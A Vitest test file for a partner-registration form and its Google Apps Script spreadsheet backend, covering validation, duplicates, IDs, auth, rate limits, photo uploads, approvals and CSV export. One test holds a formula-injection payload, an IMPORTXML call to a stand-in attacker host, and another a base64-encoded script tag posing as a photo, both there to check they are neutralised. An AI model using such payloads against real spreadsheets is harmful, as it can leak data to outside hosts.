import { fileURLToPath } from 'node:url';
import { beforeEach, describe, expect, it } from 'vitest';
import {
  EMPTY,
  firstInvalidStep,
  parseFormData,
  toSheetFields,
  validateStep,
  type FormData,
} from '../src/lib/partner/form';
import type { PartnerTypeId } from '../src/lib/partner/options';
import { createAppsScript } from './apps-script-emulator';

const CODE = fileURLToPath(new URL('../../../infra/partner-sheets/Code.gs', import.meta.url));
const JPEG = '/9j/4AAQSkZJRgABAQ==';

const base: Partial<FormData> = {
  fullName: 'Ramesh Kumar',
  language: 'Hindi',
  age18: true,
  areas: ['Alpha 1', 'Beta 2'],
  pin: '201310',
  radius: '10 km',
  travel: 'Yes',
  confirmCorrect: true,
  agreeContact: true,
  acceptTerms: true,
};
const byType: Record<PartnerTypeId, Partial<FormData>> = {
  individual: {
    primaryCategory: 'Painter',
    secondary: ['Mason'],
    experience: '3-5 years',
    teamSize: 'Only Me',
    availability: 'Full Time',
  },
  contractor: {
    businessName: 'RK Contractors',
    primaryCategory: 'Civil Construction',
    experience: '10+ years',
    teamSize: '11-25 Workers',
    completed: '1-10',
    gst: 'Yes',
  },
  agency: {
    businessName: 'CleanCo',
    services: ['Deep Cleaning', 'Painting'],
    experience: '1-3 years',
    staff: '6-15 Staff',
    businessReg: '00123',
  },
  supplier: {
    businessName: 'Setu Traders',
    products: ['Cement', 'Hardware'],
    supplyType: 'Retail',
    delivery: 'Yes',
    deliveryRadius: '15 km',
  },
  equipment: {
    businessName: 'JCB Rentals',
    equipment: ['JCB / Excavator'],
    rental: ['Daily'],
    delivery: 'No',
    quantity: '3',
  },
  consultant: {
    profession: 'Architect',
    qualification: 'B.Arch',
    experience: '5-10 years',
    license: 'CA/2015/001',
  },
};
const TYPES = Object.keys(byType) as PartnerTypeId[];
const form = (type: PartnerTypeId, mobile: string, extra: Partial<FormData> = {}): FormData => ({
  ...EMPTY,
  ...base,
  ...byType[type],
  partnerType: type,
  mobile,
  ...extra,
});

let app: ReturnType<typeof createAppsScript>;
let secret: string;
let n = 0;
const send = (d: FormData, extra: Record<string, unknown> = {}) =>
  app.post({
    secret,
    submissionKey: `key-${String(++n).padStart(8, '0')}`,
    fields: toSheetFields(d, 'facebook / cpc / gn-500'),
    ...extra,
  });
const regs = () => app.sheet('Partner_Registrations').records();
/** Reads a count from the dashboard by its label. */
const dash = (label: string) => {
  for (const row of app.sheet('Dashboard').cells) {
    const i = (row ?? []).indexOf(label);
    if (i !== -1) return row![i + 1];
  }
};

beforeEach(() => {
  app = createAppsScript(CODE);
  app.gs.setup!();
  secret = app.props.get('SHARED_SECRET')!;
});

describe('form rules', () => {
  it.each(TYPES)('accepts a complete %s form', (type) => {
    expect(firstInvalidStep(form(type, '9876543210'))).toBe(-1);
  });
  it('rejects bad mobile numbers and PIN codes', () => {
    for (const mobile of ['12345', '5876543210', '98765432101', 'abc'])
      expect(validateStep(1, form('individual', mobile)).mobile).toBeDefined();
    for (const mobile of ['9876543210', '+91 98765 43210', '09876543210'])
      expect(validateStep(1, form('individual', mobile)).mobile).toBeUndefined();
    expect(validateStep(3, form('individual', '9876543210', { pin: '0123' })).pin).toBeDefined();
  });
  it('requires consent, age and a WhatsApp number that is valid when given', () => {
    expect(firstInvalidStep(form('individual', '9876543210', { acceptTerms: false }))).toBe(5);
    expect(firstInvalidStep(form('individual', '9876543210', { age18: false }))).toBe(1);
    const other = { sameWhatsapp: false, whatsapp: '123' };
    expect(firstInvalidStep(form('individual', '9876543210', other))).toBe(1);
  });
  it('ignores unknown keys, wrong types and options that do not exist', () => {
    const d = parseFormData({ ...form('individual', '9876543210'), areas: 'x', evil: 1 });
    expect(d).not.toHaveProperty('evil');
    expect(d.areas).toEqual([]);
    const fake = form('individual', '9876543210', { primaryCategory: 'Astronaut' });
    expect(firstInvalidStep(fake)).toBe(2);
  });
  it('drops answers that belong to another partner type', () => {
    const d = form('individual', '9876543210', { businessName: 'Old', gst: 'Yes' });
    expect(toSheetFields(d, 'x')).toMatchObject({ Business_Name: '', GST_Status: '' });
  });
});

describe('Google Apps Script', () => {
  it('creates every tab with the agreed columns first', () => {
    const head = app.sheet('Partner_Registrations').cells[0]!;
    expect(head[0]).toBe('Timestamp');
    expect(head[37]).toBe('Remarks');
    for (const t of ['Verification_Records', 'Referral_Tracking', 'Field_Executives', 'Dashboard'])
      expect(app.sheet(t)).toBeDefined();
    expect(app.state.name).toBe('Abhiyantri Setu – Partner Registration CRM');
  });

  it('saves all six partner types, with unique IDs and dashboard counts', () => {
    const replies = TYPES.map((t, i) => send(form(t, `987654321${i}`)));
    expect(replies.every((r) => r.ok)).toBe(true);
    const ids = replies.map((r) => r.registrationId);
    expect(new Set(ids).size).toBe(6);
    ids.forEach((id, i) => expect(id).toMatch(new RegExp(`^AS-GN-\\d{8}-000${i + 1}$`)));

    const rows = regs();
    expect(rows).toHaveLength(6);
    expect(rows[0]).toMatchObject({
      Registration_ID: ids[0],
      Partner_Type: 'Individual Skilled Professional',
      Full_Name: 'Ramesh Kumar',
      Mobile_Number: '9876543210',
      WhatsApp_Number: '9876543210',
      Primary_Category: 'Painter',
      Secondary_Categories: 'Mason',
      Service_Areas: 'Alpha 1, Beta 2',
      PIN_Code: '201310',
      Consent: 'YES',
      Acquisition_Source: 'facebook / cpc / gn-500',
      Registration_Status: 'REGISTERED',
      Verification_Status: 'PENDING',
    });
    expect(rows[0]!.Timestamp).toBeInstanceOf(Date);
    // Sheets would turn these into a date and a number if the columns were not text.
    expect(rows[1]).toMatchObject({ Completed_Projects: '1-10', Team_Size: '11-25 Workers' });
    expect(rows[2]).toMatchObject({
      Business_Registration: '00123',
      Primary_Category: 'Deep Cleaning',
    });
    expect(rows[3]).toMatchObject({
      Product_Categories: 'Cement, Hardware',
      Service_Radius: '15 km',
    });
    expect(rows[4]).toMatchObject({
      Equipment_Categories: 'JCB / Excavator',
      Equipment_Quantity: '3',
    });
    expect(rows[5]).toMatchObject({ Profession: 'Architect', License_Details: 'CA/2015/001' });

    expect(app.sheet('Verification_Records').records()).toHaveLength(6);
    expect(dash('Total Registrations')).toBe(6);
    for (const label of ['Individual Professionals', 'Contractors', 'Agencies', 'Suppliers'])
      expect(dash(label)).toBe(1);
    expect(dash('Verification Pending')).toBe(6);
    expect(dash('Alpha 1')).toBe(6);
    expect(dash('Painter')).toBe(1);
  });

  it('refuses a duplicate mobile number without revealing the first registration', () => {
    send(form('individual', '9876543210'));
    const again = send(form('contractor', '+91 98765-43210'));
    expect(again).toEqual({ ok: false, code: 'DUPLICATE_MOBILE', message: expect.any(String) });
    expect(regs()).toHaveLength(1);
  });

  it('gives the same answer when one form is sent twice', () => {
    const d = form('individual', '9876543210');
    const first = send(d, { submissionKey: 'same-key-123' });
    const second = send(d, { submissionKey: 'same-key-123' });
    expect(second).toMatchObject({ ok: true, repeat: true, registrationId: first.registrationId });
    expect(regs()).toHaveLength(1);
  });

  it('never reuses an ID after a row is deleted', () => {
    send(form('individual', '9876543210'));
    send(form('individual', '9876543211'));
    app.sheet('Partner_Registrations').cells.pop();
    expect(send(form('individual', '9876543212')).registrationId).toMatch(/-0003$/);
  });

  it('stores formula-like text as plain text', () => {
    const attack = '=IMPORTXML("http://evil.example","//a")';
    send(form('individual', '9876543210', { fullName: attack, work: '+1+1', address: '@SUM(1)' }));
    expect(regs()[0]).toMatchObject({
      Full_Name: attack,
      Previous_Work_Description: '+1+1',
      Complete_Address: '@SUM(1)',
    });
    // The CSV escapes it again, because Excel would run it.
    expect(app.gs.csvCell_!(attack)).toMatch(/^"'=IMPORTXML/);
  });

  it('refuses a wrong secret, bad JSON, missing details and ignores internal columns', () => {
    const d = form('individual', '9876543210');
    expect(send(d, { secret: 'wrong' }).code).toBe('UNAUTHORIZED');
    expect(send(d, { secret: '' }).code).toBe('UNAUTHORIZED');
    expect(app.post('not json').code).toBe('BAD_REQUEST');
    const bad = send(d, {
      fields: { ...toSheetFields(d, 'x'), Mobile_Number: '1', Consent: false },
    });
    expect(bad).toMatchObject({
      code: 'VALIDATION',
      fields: { Mobile_Number: 'INVALID', Consent: 'REQUIRED' },
    });
    expect(regs()).toHaveLength(0);
    send(d, {
      fields: { ...toSheetFields(d, 'x'), Verification_Status: 'VERIFIED', Partner_ID: 'X' },
    });
    expect(regs()[0]).toMatchObject({ Verification_Status: 'PENDING', Partner_ID: '' });
  });

  it('reports BUSY when the lock is taken or the form is flooded', () => {
    app.state.locked = true;
    expect(send(form('individual', '9876543210')).code).toBe('BUSY');
    app.state.locked = false;
    let last: Record<string, unknown> = {};
    for (let i = 0; i < 61; i++) last = app.post({ secret, fields: {} });
    expect(last.code).toBe('BUSY');
  });

  it('saves photos to Drive, and keeps the registration when Drive fails', () => {
    const photos = [
      { kind: 'profile', data: JPEG },
      { kind: 'work', data: JPEG },
      { kind: 'work', data: 'PHNjcmlwdD4=' },
    ];
    expect(send(form('individual', '9876543210'), { photos })).toMatchObject({ photosSaved: 2 });
    expect(regs()[0]!.Profile_Photo).toMatch(/^https:/);
    expect(regs()[0]!.Portfolio_Links).toMatch(/^https:/);
    app.state.driveBroken = true;
    expect(send(form('individual', '9876543211'), { photos })).toMatchObject({
      ok: true,
      photosSaved: 0,
    });
    expect(regs()).toHaveLength(2);
  });

  it('tracks referrals and carries an approval through every tab', () => {
    app.gs.appendRecord_!(app.sheet('Field_Executives'), {
      Executive_ID: 'EX01',
      Executive_Name: 'Naveen',
      Mobile: '9811111111',
    });
    const { registrationId } = send(form('individual', '9876543210', { referral: 'ex01' }));
    expect(app.sheet('Referral_Tracking').records()[0]).toMatchObject({
      Referral_ID: 'ex01',
      Referrer_Name: 'Naveen',
      Referred_Partner_ID: registrationId,
      Verification_Status: 'PENDING',
    });

    // What happens when a team member picks APPROVED in Final_Approval.
    const ver = app.sheet('Verification_Records');
    const col = ver.cells[0]!.indexOf('Final_Approval') + 1;
    const cell = ver.getRange(2, col) as { setValue: (v: string) => void };
    cell.setValue('APPROVED');
    app.gs.onEdit!({ range: cell });

    expect(regs()[0]).toMatchObject({
      Verification_Status: 'VERIFIED',
      Partner_ID: 'AS-PTR-00001',
    });
    expect(ver.records()[0]).toMatchObject({ Partner_ID: 'AS-PTR-00001' });
    expect(ver.records()[0]!.Approval_Date).toBeInstanceOf(Date);
    expect(app.sheet('Referral_Tracking').records()[0]).toMatchObject({
      Referred_Partner_ID: 'AS-PTR-00001',
      Verification_Status: 'VERIFIED',
    });
    expect(dash('Verified Partners')).toBe(1);
    expect(dash('Verification Pending')).toBe(0);
  });

  it('exports CSV and shows nothing about registrations to the public', () => {
    send(form('individual', '9876543210'));
    app.gs.exportCsv!();
    expect(app.files.at(-1)!.name).toMatch(/\.csv$/);
    expect(app.alerts.at(-1)).toMatch(/^1 rows exported/);
    const pub = (app.gs.doGet!({}) as { text: string }).text;
    expect(Object.keys(JSON.parse(pub))).toEqual(['ok', 'service', 'version']);
  });
});
